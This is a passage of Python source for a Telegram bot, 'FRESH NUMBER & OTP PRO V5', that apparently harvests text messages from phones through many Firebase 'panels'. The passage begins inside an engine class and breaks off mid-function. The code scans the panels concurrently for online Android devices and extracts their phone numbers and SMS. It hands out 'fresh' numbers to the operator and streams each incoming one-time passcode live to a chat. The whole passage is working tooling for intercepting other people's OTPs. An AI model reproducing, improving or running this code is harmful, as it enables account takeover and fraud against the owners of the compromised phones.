    async def _fb_get_json(self, url: str, timeout_sec: float = 4.0) -> Tuple[int, Any]:
        s = await self.get_session()
        try:
            async with s.get(url, timeout=timeout_sec) as r:
                if r.status == 200:
                    return 200, await r.json(content_type=None)
                return r.status, None
        except Exception:
            return 0, None

    async def _detect_sms_subpath_and_messages(
        self, base: str, key: str, cid: str, hint: Optional[str] = None
    ) -> Tuple[str, Any]:
        subpaths = [hint] + [sp for sp in SMS_SUBPATHS if sp != hint] if hint else ["messages", "sms", "inbox"]
        for sp in subpaths[:4]:
            st, data = await self._fb_get_json(_fb_url(base, f"{sp}/{cid}.json", key), 3.5)
            if st == 200 and isinstance(data, (dict, list)) and data:
                PANEL_SUBPATH_CACHE[base] = sp
                return sp, data
        return hint or "messages", None

    async def _fetch_client_record(self, base: str, key: str, cid: str, root_hint: Optional[str] = None) -> Optional[dict]:
        roots = [root_hint] + [rk for rk in ROOT_KEYS[:3] if rk != root_hint] if root_hint else ROOT_KEYS[:3]
        for rk in roots:
            st, cdata = await self._fb_get_json(_fb_url(base, f"{rk}/{cid}.json", key), 2.5)
            if st == 200 and isinstance(cdata, dict) and cdata:
                return cdata
        return None

    def _build_vitality(self, parsed_msgs: List[Tuple[float, str, str, str, dict]], cdata: Optional[dict]) -> Dict[str, Any]:
        last_ts = parsed_msgs[0][0] if parsed_msgs else 0.0
        msg_count = len(parsed_msgs)
        battery = "N/A"
        model = "Android"
        client_online = False

        if isinstance(cdata, dict):
            b_lvl = cdata.get("battery") or cdata.get("batteryLevel") or cdata.get("batteryPercentage")
            if b_lvl is not None:
                battery = str(b_lvl) if "%" in str(b_lvl) else f"{b_lvl}%"
            m_name = cdata.get("model") or cdata.get("deviceModel") or cdata.get("manufacturer") or cdata.get("deviceName")
            if m_name:
                model = str(m_name).strip()[:32]
            client_online = _is_online(cdata)

        if last_ts > 0:
            rel_str, _ = format_msg_time(last_ts)
            diff_sec = max(0.0, (time.time() * 1000.0 - last_ts) / 1000.0)
            if client_online:
                badge = f"🟢 Online (SMS {rel_str})"
            elif diff_sec <= 600:
                badge = f"🟡 Recent ({rel_str})"
            else:
                badge = f"🔴 Offline ({rel_str})"
        else:
            badge = "🟢 Online (No Valid SMS)" if client_online else "🔴 Offline"

        return {
            "online": client_online,
            "badge": badge,
            "last_ts": last_ts,
            "battery": battery,
            "model": model,
            "msg_count": msg_count,
        }

    async def check_device_vitality(self, panel_entry: str, cid: str, sp_hint: Optional[str] = None) -> Dict[str, Any]:
        base, key = _parse_panel_entry(panel_entry)
        (_, msgs_raw), cdata = await asyncio.gather(
            self._detect_sms_subpath_and_messages(base, key, cid, hint=sp_hint or PANEL_SUBPATH_CACHE.get(base)),
            self._fetch_client_record(base, key, cid)
        )
        parsed = parse_messages_list(msgs_raw, include_future=False) if msgs_raw else []
        return self._build_vitality(parsed, cdata)

    async def fetch_latest_5_messages(self, panel_entry: str, cid: str, phone: str, sp_hint: Optional[str] = None) -> str:
        base, key = _parse_panel_entry(panel_entry)
        sp, msgs_raw = await self._detect_sms_subpath_and_messages(base, key, cid, hint=sp_hint or PANEL_SUBPATH_CACHE.get(base))
        if not msgs_raw:
            return f"📭 Inbox is empty on device <code>{html.escape(cid)}</code>."

        parsed = parse_messages_list(msgs_raw, include_future=False)
        if not parsed:
            return f"📭 Koi valid current/past SMS nahi mila (future/pinned skipped) on <code>{html.escape(cid)}</code>."

        top5 = parsed[:5]
        latest_ts = top5[0][0]
        rel_time, exact_time = format_msg_time(latest_ts)

        out = [
            f"📩 <b>LATEST SMS FOR</b> <code>{html.escape(phone)}</code>",
            "━━━━━━━━━━━━━━━━━━━━━━",
            f"🕒 <b>LATEST VALID SMS (IST):</b> <code>{exact_time} ({rel_time})</code>",
            f"📂 <b>Subpath:</b> <code>/{html.escape(sp)}</code>",
            "━━━━━━━━━━━━━━━━━━━━━━\n",
        ]
        for i, (ts_val, _, sender, body, _) in enumerate(top5, 1):
            dtime = datetime.fromtimestamp(ts_val / 1000.0, tz=IST).strftime("%d-%b %I:%M:%S %p") if ts_val > 0 else "N/A"
            otp = extract_otp(body)
            otp_line = f"\n🔑 <b>OTP:</b> <code>{html.escape(otp)}</code>" if otp else ""
            out.append(
                f"<b>{i}. [{html.escape(sender)}]</b> <i>({html.escape(dtime)} IST)</i>\n"
                f"💬 {html.escape(body)}{otp_line}\n"
            )
        out.append("━━━━━━━━━━━━━━━━━━━━━━")
        return "\n".join(out)

    async def scan_and_rank_all_devices(self, notify_chat: Optional[int] = None) -> List[Dict[str, Any]]:
        """
        2-Stage Online-First Scanner:
        Stage 1: Reads client trees (clients/devices/users) across all non-locked panels -> finds EVERY strictly online device.
        Stage 2: Concurrently fetches messages/{cid} ONLY for those online devices, drops future timestamps & pinned spam,
                 extracts verified phone, evaluates custom Sender+Msg / Bigbon filters, and ranks newest-SMS-first!
        """
        global IS_SCANNING, LAST_SCAN_TIME, LAST_SCAN_DURATION, ALL_ONLINE_CACHE
        if IS_SCANNING:
            return RANKED_DEVICES

        IS_SCANNING = True
        t0 = time.time()
        add_to_queue("🔍 Online-only rank sweep start ho raha hai...")
        try:
            with DATA_LOCK:
                panels = list(STORE.get("panels", []))
            sem = asyncio.Semaphore(max(80, int(STORE.get("concurrency", 250))))

            alive_panels = 0
            locked_panels = 0
            error_panels = 0
            online_candidates: List[Dict[str, Any]] = []

            async def stage1_panel(panel_entry: str):
                nonlocal alive_panels, locked_panels, error_panels
                base, key = _parse_panel_entry(panel_entry)
                if base in LOCKED_PANELS:
                    locked_panels += 1
                    return
                async with sem:
                    for rk in ("clients", "devices", "users"):
                        st, data = await self._fb_get_json(_fb_url(base, f"{rk}.json", key), 5.0)
                        if st == 423 or st == 401:
                            LOCKED_PANELS.add(base)
                            locked_panels += 1
                            return
                        if st == 200 and isinstance(data, dict) and data:
                            alive_panels += 1
                            for cid, dev in data.items():
                                if isinstance(dev, dict) and _is_online(dev):
                                    online_candidates.append({
                                        "panel": base,
                                        "panel_entry": panel_entry,
                                        "cid": str(cid),
                                        "root_key": rk,
                                        "cdata": dev,
                                    })
                            return
                    error_panels += 1

            await asyncio.gather(*[stage1_panel(p) for p in panels], return_exceptions=True)

            STATS["alive_panels"] = alive_panels
            STATS["locked_panels"] = locked_panels
            STATS["error_panels"] = error_panels
            STATS["total_online_raw"] = len(online_candidates)
            add_to_queue(f"📡 Stage 1: {alive_panels} alive panels, {len(online_candidates)} online devices mile!")

            # Stage 2: Fetch SMS messages for every online device concurrently
            enriched_online: List[Dict[str, Any]] = []
            msg_sem = asyncio.Semaphore(max(80, int(STORE.get("concurrency", 250))))

            async def stage2_device(cand: Dict[str, Any]):
                base = cand["panel"]
                _, key = _parse_panel_entry(cand["panel_entry"])
                cid = cand["cid"]
                cdata = cand["cdata"]
                async with msg_sem:
                    sp, msgs_raw = await self._detect_sms_subpath_and_messages(base, key, cid, hint=PANEL_SUBPATH_CACHE.get(base))
                    # Fallback: sometimes messages live embedded inside cdata['messages'] or cdata['sms']
                    if not msgs_raw and isinstance(cdata, dict):
                        for emb in ("messages", "sms", "inbox"):
                            if isinstance(cdata.get(emb), (dict, list)) and cdata.get(emb):
                                msgs_raw = cdata.get(emb)
                                sp = f"{cand['root_key']}/{cid}/{emb}"
                                break

                    parsed_msgs = parse_messages_list(msgs_raw, include_future=False) if msgs_raw else []

                    phone = extract_phone_from_client_dict(cdata)
                    if not phone and msgs_raw:
                        phone = extract_phone_from_messages(msgs_raw)
                    if not phone or len(phone) != 10 or phone[0] not in "6789":
                        return

                    vitality = self._build_vitality(parsed_msgs, cdata)
                    if not vitality["online"]:
                        return

                    last_ts = parsed_msgs[0][0] if parsed_msgs else 0.0
                    enriched_online.append({
                        "panel": base,
                        "panel_entry": cand["panel_entry"],
                        "cid": cid,
                        "phone": phone,
                        "sms_subpath": sp,
                        "root_key": cand["root_key"],
                        "last_msg_ts": last_ts,
                        "sms_count": len(parsed_msgs),
                        "vitality": vitality,
                        "parsed_msgs": parsed_msgs,
                    })

            await asyncio.gather(*[stage2_device(c) for c in online_candidates], return_exceptions=True)

            # Dedupe by phone keeping newest valid IST last_msg_ts
            by_phone: Dict[str, Dict[str, Any]] = {}
            for item in enriched_online:
                ph = item["phone"]
                prev = by_phone.get(ph)
                if prev is None or item["last_msg_ts"] > prev["last_msg_ts"]:
                    by_phone[ph] = item

            deduped = list(by_phone.values())
            deduped.sort(key=lambda x: x.get("last_msg_ts", 0.0), reverse=True)

            with DATA_LOCK:
                ALL_ONLINE_CACHE = deduped
            rebuild_filtered_pools_from_cache()

            LAST_SCAN_TIME = time.time()
            LAST_SCAN_DURATION = round(LAST_SCAN_TIME - t0, 2)
            STATS["scans_completed"] += 1
            add_to_queue(
                f"✅ Sweep {LAST_SCAN_DURATION}s | Online={STATS['total_online_raw']} | "
                f"LiveReady={STATS['total_live_numbers']} | FilteredOut={STATS['filtered_out']}"
            )

            if notify_chat:
                safe_send_message(
                    notify_chat,
                    f"✅ <b>Online Scan &amp; Rank Complete!</b>\n"
                    f"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                    f"🟢 <b>Total Live Numbers (Filtered):</b> <code>{STATS['total_live_numbers']}</code>\n"
                    f"📡 <b>Raw Online Devices:</b> <code>{STATS['total_online_raw']}</code>\n"
                    f"🧹 <b>Filtered Out:</b> <code>{STATS['filtered_out']}</code> | 🚫 <b>Used Skipped:</b> <code>{len(USED_NUMBERS)}</code>\n"
                    f"📂 <b>Panels:</b> <code>{alive_panels}</code> Alive / <code>{locked_panels}</code> Locked (423)\n"
                    f"⏱ <b>Time:</b> <code>{LAST_SCAN_DURATION}s</code>",
                    parse_mode="HTML",
                    reply_markup=get_reply_keyboard()
                )
            return RANKED_DEVICES
        finally:
            IS_SCANNING = False

    async def background_prewarmer(self):
        await asyncio.sleep(1.5)
        while True:
            try:
                if STORE.get("auto_prewarm", True):
                    with DATA_LOCK:
                        panels_cnt = len(STORE.get("panels", []))
                        cache_empty = len(ALL_ONLINE_CACHE) == 0
                    # Run initial scan if empty, or periodic refresh every 4 minutes
                    stale = (LAST_SCAN_TIME == 0.0) or ((time.time() - LAST_SCAN_TIME) > 240.0)
                    if panels_cnt > 0 and (cache_empty or stale) and not IS_SCANNING:
                        await self.scan_and_rank_all_devices()
                await asyncio.sleep(10.0)
            except asyncio.CancelledError:
                break
            except Exception as e:
                logger.debug(f"Prewarmer notice: {e}")
                await asyncio.sleep(10.0)

    async def stream_device_otps(self, target: Dict[str, Any], tid: str, chat_id: int):
        phone = target["phone"]
        cid = target["cid"]
        panel_entry = target.get("panel_entry") or target["panel"]
        base, key = _parse_panel_entry(panel_entry)
        sp_hint = target.get("sms_subpath") or PANEL_SUBPATH_CACHE.get(base) or "messages"

        persist_used_number(phone)
        rebuild_filtered_pools_from_cache()
        seen_mids: Set[str] = set()

        sp, init_data = await self._detect_sms_subpath_and_messages(base, key, cid, hint=sp_hint)
        if isinstance(init_data, dict):
            seen_mids.update(str(k) for k in init_data.keys())
        elif isinstance(init_data, list):
            seen_mids.update(str(i) for i in range(len(init_data)))

        add_to_queue(f"📡 Live stream ON for {phone} (/{sp})")

        try:
            while True:
                await asyncio.sleep(1.0)
                st, data = await self._fb_get_json(_fb_url(base, f"{sp}/{cid}.json", key), 3.0)
                if st != 200 or not data:
                    continue

                items = data.items() if isinstance(data, dict) else [(str(idx), v) for idx, v in enumerate(data) if v is not None]
                now_ms = time.time() * 1000.0
                for mid, mdata in items:
                    mid_s = str(mid)
                    if mid_s in seen_mids:
                        continue
                    seen_mids.add(mid_s)
                    if mid_s.lower().startswith("zzzz") or not isinstance(mdata, dict):
                        continue

                    ts_ms = get_msg_timestamp_ms(mdata, mid_s, now_ms=now_ms)
                    if ts_ms <= 0:
                        continue  # Ignore future/invalid timestamp spam

                    txt = str(mdata.get("message") or mdata.get("body") or mdata.get("text") or mdata.get("content") or "").strip()
                    sender = str(mdata.get("sender") or mdata.get("from") or mdata.get("address") or "UNKNOWN").strip()
                    if not txt:
                        continue

                    otp = extract_otp(txt)
                    now_ist = datetime.now(IST).strftime("%I:%M:%S %p IST")
                    STATS["live_sms"] += 1
                    if otp:
                        STATS["live_otps"] += 1
                    if tid in ACTIVE_STREAMS:
                        ACTIVE_STREAMS[tid]["hits"] += 1

                    add_to_queue(f"🔥 LIVE SMS {phone} [{sender}]: {otp or txt[:32]}")

                    alert_text = (
                        f"🔥 <b>INCOMING LIVE OTP / SMS!</b>\n"
                        f"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                        f"📱 <b>Phone:</b> <code>{html.escape(phone)}</code>\n"
                        f"🏢 <b>Sender:</b> <code>{html.escape(sender)}</code>\n"
                        f"🕒 <b>Time:</b> <code>{now_ist}</code>\n"
                    )
                    if otp:
                        alert_text += f"\n🔑 <b>LIVE OTP:</b> <code>{html.escape(otp)}</code>\n"
                    alert_text += f"\n💬 <blockquote>{html.escape(txt)}</blockquote>"

                    kb = types.InlineKeyboardMarkup(row_width=2)
                    kb.add(
                        ib("📩 Latest 5 Msg", f"fetch:{tid}", "primary"),
                        ib("⏹ Stop Stream", f"stop_one:{tid}", "danger")
                    )
                    safe_send_message(chat_id, alert_text, parse_mode="HTML", reply_markup=kb)
        except asyncio.CancelledError:
            add_to_queue(f"⏹ Stream stopped: {phone}")
            raise
        finally:
            ACTIVE_STREAMS.pop(tid, None)

    async def lookup_phone_across_cache(self, phone: str) -> Optional[Dict[str, Any]]:
        with DATA_LOCK:
            for pool in (CLAIMED_POOL, ALL_ONLINE_CACHE, RANKED_DEVICES):
                for item in pool:
                    if item.get("phone") == phone:
                        return dict(item)
        return None


def _run_async(coro, timeout=35):
    if ENGINE_LOOP is None:
        raise RuntimeError("Async engine loop not running")
    fut = asyncio.run_coroutine_threadsafe(coro, ENGINE_LOOP)
    return fut.result(timeout=timeout)


def _fire_async(coro):
    if ENGINE_LOOP is None:
        return None
    return asyncio.run_coroutine_threadsafe(coro, ENGINE_LOOP)


def start_engine_loop():
    global ENGINE_LOOP, ENGINE_THREAD, ENGINE_INSTANCE
    if ENGINE_THREAD and ENGINE_THREAD.is_alive():
        return
    ready = threading.Event()

    def _runner():
        global ENGINE_LOOP, ENGINE_INSTANCE
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)
        ENGINE_LOOP = loop
        ENGINE_INSTANCE = FreshEngine()
        loop.create_task(ENGINE_INSTANCE.background_prewarmer())
        ready.set()
        loop.run_forever()

    ENGINE_THREAD = threading.Thread(target=_runner, daemon=True)
    ENGINE_THREAD.start()
    ready.wait(timeout=5)


# ─── REPLY KEYBOARD & UI BUILDERS ────────────────────────────────────────────
def get_reply_keyboard() -> types.ReplyKeyboardMarkup:
    markup = types.ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    markup.add(
        types.KeyboardButton("⚡ Extract Fresh Number"),
        types.KeyboardButton("📊 Live Rank Top 10")
    )
    markup.add(
        types.KeyboardButton("📋 My Claimed Numbers"),
        types.KeyboardButton("📡 Live Radar")
    )
    markup.add(
        types.KeyboardButton("🎯 Filter Rules"),
        types.KeyboardButton("🔄 Re-Scan Online")
    )
    markup.add(
        types.KeyboardButton("📂 Panels"),
        types.KeyboardButton("➕ Add Panels")
    )
    markup.add(
        types.KeyboardButton("⚙️ Settings"),
        types.KeyboardButton("⏹ Stop Streams")
    )
    return markup


def get_main_menu_text() -> str:
    with DATA_LOCK:
        panels_cnt = len(STORE.get("panels", []))
        prewarm_cnt = len(PREWARMED_QUEUE)
        claimed_cnt = len(CLAIMED_POOL)
        used_cnt = len(USED_NUMBERS)
        bb_on = STORE.get("bigbon_filter", False)
        custom_active = sum(1 for r in STORE.get("custom_filters", []) if r.get("enabled", True))
        custom_total = len(STORE.get("custom_filters", []))

    streams_cnt = len(ACTIVE_STREAMS)
    stream_lbl = f"🔥 {streams_cnt} Active" if streams_cnt else "⚪ Idle"
    scan_lbl = "🔄 Scanning..." if IS_SCANNING else ("🟢 Online Engine Active" if LAST_SCAN_TIME > 0 else "🟡 Initializing")
    last_ago = f"{int(time.time() - LAST_SCAN_TIME)}s ago" if LAST_SCAN_TIME > 0 else "Pending"

    return (
        "📱 <b>FRESH NUMBER &amp; OTP PRO V5</b> ⚡\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🟢 <b>TOTAL LIVE NUMBERS:</b> <b>{STATS['total_live_numbers']}</b> <i>(Strict Online &amp; Filtered)</i>\n"
        f"📡 <b>Raw Online Devices:</b> <code>{STATS['total_online_raw']}</code> | ⚡ <b>Instant Ready:</b> <code>{prewarm_cnt}</code>\n"
        f"⚙️ <b>Engine:</b> {scan_lbl} <i>(Last: {last_ago}, {LAST_SCAN_DURATION}s)</i>\n"
        f"📂 <b>Panels:</b> <code>{panels_cnt}</code> (🟢 {STATS['alive_panels']} Alive | 🔒 {STATS['locked_panels']} Locked)\n"
        f"🎯 <b>Filters ({custom_active}/{custom_total} Rules | Bigbon {'ON' if bb_on else 'OFF'}):</b>\n"
        f"   <i>{get_active_filters_summary()}</i>\n"
        f"🔥 <b>Live Streams:</b> {stream_lbl} | 🔑 <b>OTPs:</b> <code>{STATS['live_otps']}</code>\n"
        f"📋 <b>Claimed:</b> <code>{claimed_cnt}</code> | 🚫 <b>Used:</b> <code>{used_cnt}</code> | 🧹 <b>Filtered Out:</b> <code>{STATS['filtered_out']}</code>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        "👇 <b>Neeche ReplyKeyboard buttons se use karein (Spam-Free!):</b>\n"
        "💡 <i>Panels add karne ke liye direct <code>.txt</code> file ya URLs bhejein.</i>"
    )


def get_main_menu_keyboard() -> types.InlineKeyboardMarkup:
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(
        ib(f"⚡ Extract ({STATS['total_live_numbers']} Live)", "extract_fresh", "success"),
        ib("🔄 Refresh Dashboard", "main_menu", "primary")
    )
    kb.add(
        ib("🎯 Filter Rules", "filter_menu", "primary"),
        ib("🔄 Re-Scan Online", "rescan_now", "primary")
    )
    return kb


def send_dashboard(chat_id: int, message_id: Optional[int] = None, attach_reply_kb: bool = False):
    global DASHBOARD_MSG_ID
    if attach_reply_kb:
        res = safe_send_message(chat_id, get_main_menu_text(), parse_mode="HTML", reply_markup=get_reply_keyboard())
        if res:
            DASHBOARD_MSG_ID = res.message_id
        return res
    res = safe_edit_or_send(chat_id, message_id, get_main_menu_text(), reply_markup=get_main_menu_keyboard())
    if res:
        DASHBOARD_MSG_ID = res.message_id
    return res


def generate_live_radar_text() -> str:
    with DATA_LOCK:
        panels_cnt = len(STORE.get("panels", []))
        prewarm_cnt = len(PREWARMED_QUEUE)
        used_cnt = len(USED_NUMBERS)

    with LIVE_LOCK:
        logs = list(LIVE_QUEUE[-8:])
    log_text = "\n".join(html.escape(l) for l in logs) if logs else "⚡ Engine active..."

    stream_lines = []
    for tid, sinfo in list(ACTIVE_STREAMS.items())[:5]:
        t = sinfo["target"]
        age = int(time.time() - sinfo["started_at"])
        stream_lines.append(f"• <code>{html.escape(t['phone'])}</code> ({sinfo['hits']} hits, {age}s)")
    stream_block = "\n".join(stream_lines) if stream_lines else "<i>No active OTP stream</i>"

    return (
        "┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓\n"
        "   📡 <b>FRESH OTP LIVE RADAR</b> ⚡\n"
        "┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛\n"
        f"• 🟢 <b>Total Live Numbers:</b> <b>{STATS['total_live_numbers']}</b> (Online: <code>{STATS['total_online_raw']}</code>)\n"
        f"• ⚡ <b>Instant Ready:</b> <code>{prewarm_cnt}</code> | 🧹 <b>Filtered Out:</b> <code>{STATS['filtered_out']}</code>\n"
        f"• 📂 <b>Panels:</b> <code>{panels_cnt}</code> (🟢 {STATS['alive_panels']} | 🔒 {STATS['locked_panels']}) | ⏱ <code>{LAST_SCAN_DURATION}s</code>\n"
        f"• 📱 <b>Dispensed:</b> <code>{STATS['dispensed']}</code> | 🔑 <b>OTPs:</b> <b>{STATS['live_otps']}</b> | 🚫 <b>Used:</b> <code>{used_cnt}</code>\n"
        f"• 🎯 <b>Filters:</b> <i>{get_active_filters_summary()}</i>\n\n"
        f"📡 <b>ACTIVE STREAMS ({len(ACTIVE_STREAMS)}):</b>\n{stream_block}\n\n"
        f"📋 <b>ENGINE LOGS:</b>\n<blockquote>{log_text}</blockquote>"
    )


def send_live_radar_message(chat_id: int, message_id: Optional[int] = None):
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(ib("🔄 Refresh Radar", "live_radar", "primary"), ib("🏠 Dashboard", "main_menu", "primary"))
    safe_edit_or_send(chat_id, message_id, generate_live_radar_text(), reply_markup=kb)


def send_filter_menu_message(chat_id: int, message_id: Optional[int] = None):
    with DATA_LOCK:
        bb_on = STORE.get("bigbon_filter", False)
        rules = [dict(r) for r in STORE.get("custom_filters", [])]

    lines = [
        "🎯 <b>SENDER &amp; MESSAGE FILTER ENGINE</b>",
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━",
        f"🟢 <b>Total Live Passing Numbers:</b> <b>{STATS['total_live_numbers']}</b> / <code>{STATS['total_online_raw']}</code>",
        f"🎯 <b>Bigbon 7D Exclude:</b> {'🟢 ON' if bb_on else '⚪ OFF'} | 🧹 <b>Blocked:</b> <code>{STATS['filtered_out']}</code>",
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n",
    ]
    if rules:
        for i, r in enumerate(rules, 1):
            st_icon = "🟢" if r.get("enabled", True) else "⚪"
            mode_badge = "🚫 EXCLUDE" if r.get("mode", "exclude") == "exclude" else "✅ ONLY MATCH"
            s_val = html.escape(str(r.get("sender") or "*"))
            m_val = html.escape(str(r.get("msg") or "*"))
            lines.append(
                f"<b>{i}. {st_icon} {html.escape(r.get('name', 'Rule'))}</b> [{mode_badge}]\n"
                f"   🏢 Sender: <code>{s_val}</code> | 💬 Msg: <code>{m_val}</code>"
            )
    else:
        lines.append("<i>Koi custom rule set nahi hai. Add button dabakar Sender aur Msg set karein!</i>")

    lines.append("\n━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(
        ib("➕ Add Sender+Msg Filter", "add_filter_wizard", "success"),
        ib("🟢 Bigbon: ON" if bb_on else "⚪ Bigbon: OFF", "toggle_bigbon", "success" if bb_on else "primary")
    )
    for idx, r in enumerate(rules[:8]):
        rid = r["id"]
        st_icon = "🟢" if r.get("enabled", True) else "⚪"
        short_name = (r.get("name") or f"Rule {idx+1}")[:18]
        kb.add(
            ib(f"{st_icon} {short_name}", f"toggle_rule:{rid}", "primary"),
            ib(f"🗑 Delete #{idx+1}", f"del_rule:{rid}", "danger")
        )
    kb.add(ib("⚡ Extract Filtered", "extract_fresh", "success"), ib("🏠 Dashboard", "main_menu", "primary"))
    safe_edit_or_send(chat_id, message_id, "\n".join(lines), reply_markup=kb)


def send_settings_menu(chat_id: int, message_id: Optional[int] = None):
    with DATA_LOCK:
        prewarm_t = STORE.get("prewarm_target", 20)
        conc = STORE.get("concurrency", 250)
        online_only = STORE.get("online_only", True)
        multi_s = STORE.get("multi_stream", True)
        auto_pw = STORE.get("auto_prewarm", True)

    txt = (
        "⚙️ <b>ENGINE PERFORMANCE SETTINGS</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"💓 <b>Strict Online Only:</b> {'🟢 ON (Recommended)' if online_only else '⚪ OFF'}\n"
        f"⚡ <b>Buffer Size:</b> <code>{prewarm_t} numbers</code> | 🚀 <b>Concurrency:</b> <code>{conc}</code>\n"
        f"🔀 <b>Multi-Stream Mode:</b> {'🟢 ON' if multi_s else '⚪ OFF'} | 🔁 <b>Auto Scan:</b> {'🟢 ON' if auto_pw else '⚪ OFF'}\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
    )
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(
        ib(f"⚡ Buffer: {prewarm_t}", "cycle_prewarm_target", "primary"),
        ib(f"🚀 Conc: {conc}", "cycle_concurrency", "primary")
    )
    kb.add(
        ib("🔀 Multi-Stream: ON" if multi_s else "🔀 Multi-Stream: OFF", "toggle_multi_stream", "success" if multi_s else "primary"),
        ib("🔁 Auto Scan: ON" if auto_pw else "🔁 Auto Scan: OFF", "toggle_auto_prewarm", "success" if auto_pw else "danger")
    )
    kb.add(
        ib(f"🗑 Clear Used ({len(USED_NUMBERS)})", "clear_used", "danger"),
        ib("🏠 Dashboard", "main_menu", "primary")
    )
    safe_edit_or_send(chat_id, message_id, txt, reply_markup=kb)


def send_panels_list_message(chat_id: int, message_id: Optional[int] = None):
    with DATA_LOCK:
        panels = list(STORE.get("panels", []))
    total = len(panels)
    if total == 0:
        kb = types.InlineKeyboardMarkup()
        kb.add(ib("➕ Add Panel", "add_panel", "success"))
        safe_edit_or_send(chat_id, message_id, "📂 <b>No panels loaded yet.</b>", reply_markup=kb)
        return

    shown = panels[:25]
    txt = (
        f"📂 <b>Loaded Panels ({total} Total)</b>\n"
        f"🟢 <b>Alive:</b> <code>{STATS['alive_panels']}</code> | 🔒 <b>Locked (423):</b> <code>{STATS['locked_panels']}</code>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
    )
    for idx, p in enumerate(shown, 1):
        base, _ = _parse_panel_entry(p)
        badge = "🔒" if base in LOCKED_PANELS else "🟢"
        txt += f"<b>{idx}.</b> {badge} <code>{html.escape(base)}</code>\n"
    if total > 25:
        txt += f"\n<i>...aur {total - 25} panels loaded hain.</i>"

    kb = types.InlineKeyboardMarkup(row_width=2)
    if LOCKED_PANELS:
        kb.add(ib(f"🧹 Remove Locked ({len(LOCKED_PANELS)})", "prune_locked_panels", "danger"), ib("🗑 Clear All", "clear_panels_prompt", "danger"))
    else:
        kb.add(ib("➕ Add More", "add_panel", "success"), ib("🗑 Clear All", "clear_panels_prompt", "danger"))
    kb.add(ib("🔄 Re-Scan Online", "rescan_now", "primary"), ib("🏠 Dashboard", "main_menu", "primary"))
    safe_edit_or_send(chat_id, message_id, txt, reply_markup=kb)


def send_claimed_menu(chat_id: int, message_id: Optional[int] = None):
    with DATA_LOCK:
        claimed = list(CLAIMED_POOL[:12])
    if not claimed:
        safe_edit_or_send(
            chat_id, message_id,
            "📋 <b>MY CLAIMED NUMBERS</b>\n━━━━━━━━━━━━━━━━━━━━━━\nAbhi tak koi number claim nahi kiya hai. Tap <b>⚡ Extract Fresh Number</b>!"
        )
        return

    lines = [
        f"📋 <b>MY CLAIMED NUMBERS ({len(CLAIMED_POOL)})</b>",
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━",
    ]
    kb = types.InlineKeyboardMarkup(row_width=2)
    for i, c in enumerate(claimed, 1):
        p = c["phone"]
        v = c.get("vitality", {})
        badge = v.get("badge", "🟢 Online")
        cmin = int(max(0, time.time() - c.get("claimed_at", time.time())) / 60)
        cstr = f"{cmin}m ago" if cmin > 0 else "just now"
        lines.append(f"<b>{i}.</b> <code>{p}</code> — {badge} <i>({cstr})</i>")
        tid = register_target(c)
        kb.add(ib(f"📱 {p}", f"manage:{tid}", "primary"), ib("⚡ Stream OTP", f"stream:{tid}", "success"))

    lines.append("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")
    kb.add(ib("🔄 Refresh Status", "refresh_claimed", "primary"), ib("🗑 Clear Claimed", "clear_claimed_confirm", "danger"))
    safe_edit_or_send(chat_id, message_id, "\n".join(lines), reply_markup=kb)


def _send_live_rank_report(chat_id: int, message_id: Optional[int] = None):
    if LAST_SCAN_TIME == 0.0 and not IS_SCANNING and ENGINE_INSTANCE:
        try:
            _run_async(ENGINE_INSTANCE.scan_and_rank_all_devices(), timeout=45)
        except Exception:
            pass

    with DATA_LOCK:
        top_pool = list(RANKED_DEVICES[:10])

    if not top_pool:
        safe_edit_or_send(
            chat_id, message_id,
            f"⚠️ <b>No matching online numbers found.</b>\n🟢 Raw Online: <code>{STATS['total_online_raw']}</code> | 🧹 Filtered Out: <code>{STATS['filtered_out']}</code>\n🎯 Active Filters: <i>{get_active_filters_summary()}</i>"
        )
        return

    lines = [
        f"🏆 <b>TOP 10 LIVE ONLINE NUMBERS (IST RANKED)</b>",
        f"🟢 <b>Total Live Passing:</b> <b>{STATS['total_live_numbers']}</b> | 🎯 <i>{get_active_filters_summary()}</i>",
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━",
    ]
    kb = types.InlineKeyboardMarkup(row_width=2)
    for i, dev in enumerate(top_pool, 1):
        rel, exact = format_msg_time(dev.get("last_msg_ts", 0.0))
        v = dev.get("vitality", {})
        lines.append(
            f"<b>{i}.</b> <code>{dev['phone']}</code> | 🔋 {html.escape(str(v.get('battery', 'N/A')))}\n"
            f"   🕒 Last Valid SMS: <code>{exact} ({rel})</code>"
        )
    lines.append("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")
    kb.add(ib("⚡ Extract #1 Now", "extract_fresh", "success"), ib("🔄 Refresh Rank", "live_rank", "primary"))
    safe_edit_or_send(chat_id, message_id, "\n".join(lines), reply_markup=kb)


def dispense_fresh_number(chat_id: int):
    if not STORE.get("panels"):
        safe_send_message(chat_id, "❌ Pehle <b>➕ Add Panels</b> dabakar Firebase panels load karein.", parse_mode="HTML")
        return

    if not STORE.get("multi_stream", True) and ACTIVE_STREAMS:
        for sinfo in list(ACTIVE_STREAMS.values()):
            task = sinfo.get("task")
            if task and not task.done() and ENGINE_LOOP:
                ENGINE_LOOP.call_soon_threadsafe(task.cancel)
        ACTIVE_STREAMS.clear()

    candidate = None
    with DATA_LOCK:
        while PREWARMED_QUEUE:
            item = PREWARMED_QUEUE.pop(0)
